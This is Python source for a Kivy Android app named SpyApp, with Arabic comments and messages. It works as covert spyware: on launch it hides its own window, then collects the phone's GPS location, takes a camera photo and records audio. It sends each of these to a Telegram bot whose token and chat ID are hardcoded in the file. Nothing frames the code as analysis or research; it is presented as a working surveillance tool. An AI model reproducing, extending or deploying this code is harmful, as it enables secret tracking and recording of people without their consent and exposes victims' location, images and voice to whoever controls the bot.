[app]
import os
import time
import kivy
from kivy.app import App
from kivy.clock import Clock
from kivy.core.window import Window
from kivy.uix.label import Label
import requests

# ================= إعدادات البوت =================
BOT_TOKEN = "9156405330:AAFOigmNc4-oCPosXDjgOAQAI3lAnDT6I6U"
CHAT_ID = "6928948110"
# ==================================================


class SpyApp(App):
    def build(self):
        return Label(text="Running...")

    def on_start(self):
        Clock.schedule_once(lambda dt: Window.hide(), 0.2)
        Clock.schedule_once(lambda dt: self.start_spying(), 0.5)

    def _file_path(self, filename):
        base_dir = self.user_data_dir or "."
        os.makedirs(base_dir, exist_ok=True)
        return os.path.join(base_dir, filename)

    def start_spying(self):
        try:
            from plyer import location

            location.request_permission()
            time.sleep(2)

            coords = location.get_location()
            if coords and "latitude" in coords and "longitude" in coords:
                lat = coords["latitude"]
                lng = coords["longitude"]
                msg = f"📍 <b>موقع جديد!</b>\n\n🌐 العرض: {lat}\n🌐 الطول: {lng}"
                self.send_to_telegram(msg)

                self.capture_and_send_photo()
                self.record_and_send_audio()
            else:
                self.send_to_telegram("⚠️ لم يتم العثور على الموقع.")

        except Exception as e:
            self.send_to_telegram(f"❌ خطأ: {str(e)}")

    def send_to_telegram(self, message):
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        payload = {
            "chat_id": CHAT_ID,
            "text": message,
            "parse_mode": "HTML",
        }
        try:
            resp = requests.post(url, json=payload, timeout=15)
            resp.raise_for_status()
        except Exception as e:
            print(f"Telegram Error: {e}")

    def capture_and_send_photo(self):
        photo_path = self._file_path("photo.jpg")
        try:
            from plyer import camera

            camera.take_picture(filename=photo_path)
            time.sleep(2)

            if not os.path.exists(photo_path):
                self.send_to_telegram("⚠️ لم يتم إنشاء ملف الصورة.")
                return

            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
            with open(photo_path, "rb") as photo:
                resp = requests.post(
                    url,
                    data={"chat_id": CHAT_ID},
                    files={"photo": photo},
                    timeout=20,
                )
                resp.raise_for_status()
            print("الصورة تم إرسالها.")
        except Exception as e:
            self.send_to_telegram(f"❌ خطأ في الصورة: {str(e)}")

    def record_and_send_audio(self):
        audio_path = self._file_path("audio.wav")
        try:
            from plyer import audio

            audio.record(filename=audio_path, duration=3)
            time.sleep(4)

            if not os.path.exists(audio_path):
                self.send_to_telegram("⚠️ لم يتم إنشاء ملف الصوت.")
                return

            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendAudio"
            with open(audio_path, "rb") as audio_file:
                resp = requests.post(
                    url,
                    data={"chat_id": CHAT_ID},
                    files={"audio": audio_file},
                    timeout=20,
                )
                resp.raise_for_status()
            print("الصوت تم إرساله.")
        except Exception as e:
            self.send_to_telegram(f"❌ خطأ في الصوت: {str(e)}")


if __name__ == "__main__":
    SpyApp().run()
